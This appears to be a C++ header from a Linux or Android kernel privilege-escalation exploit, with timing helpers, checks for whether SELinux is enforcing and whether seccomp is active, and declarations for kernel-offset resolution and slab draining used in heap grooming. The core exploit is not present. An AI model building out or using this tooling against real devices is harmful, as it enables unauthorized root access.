#ifndef LSPRIVILEGE_EXPLOIT_OPS_HPP
#define LSPRIVILEGE_EXPLOIT_OPS_HPP

#include "common.h"
#include "support/status.hpp"

#include <array>

namespace lsprivilege::attack {
    inline struct timespec &exploit_t0(void) {
        static struct timespec t0;
        return t0;
    }

    inline void timer_reset(void) {
        clock_gettime(CLOCK_MONOTONIC, &exploit_t0());
    }

    inline double timer_ms(void) {
        return lsprivilege::runtime_time::runtime_elapsed_ms(&exploit_t0());
    }

    inline int32_t check_selinux_off(void) {
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        if (!efd.valid()) {
            return 0;
        }
        std::array<char, 4> b{};
        read(efd.get(), b.data(), b.size());
        return b[0] == '0';
    }

    inline int32_t enforce_readable(void) {
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        return efd.valid() ? 1 : 0;
    }

    inline int32_t process_has_seccomp(void) {
        FILE *status = fopen("/proc/self/status", "r");
        if (!status) return 0;
        auto close_status = lsprivilege::support::make_scope_exit(
            [status]() noexcept { fclose(status); });
        char line[256];
        int32_t seccomp = 0;
        while (fgets(line, sizeof(line), status)) {
            if (strncmp(line, "Seccomp:", 8) == 0) {
                seccomp = atoi(line + 8);
                break;
            }
        }
        return seccomp != 0;
    }

    void log_execution_settings(const struct lsprivilege::profile::kernel_offsets *profile);

    void resolve_profile_addresses(void);

    void install_profile(const struct lsprivilege::profile::kernel_offsets &decoded);

    void slab_drain(void);

    inline void timer_mark(const char *label) {
        pr_info("[T+%.0fms] %s\n", timer_ms(), label);
        lsprivilege::support::log_sync();
    }
} // namespace lsprivilege::attack

#endif
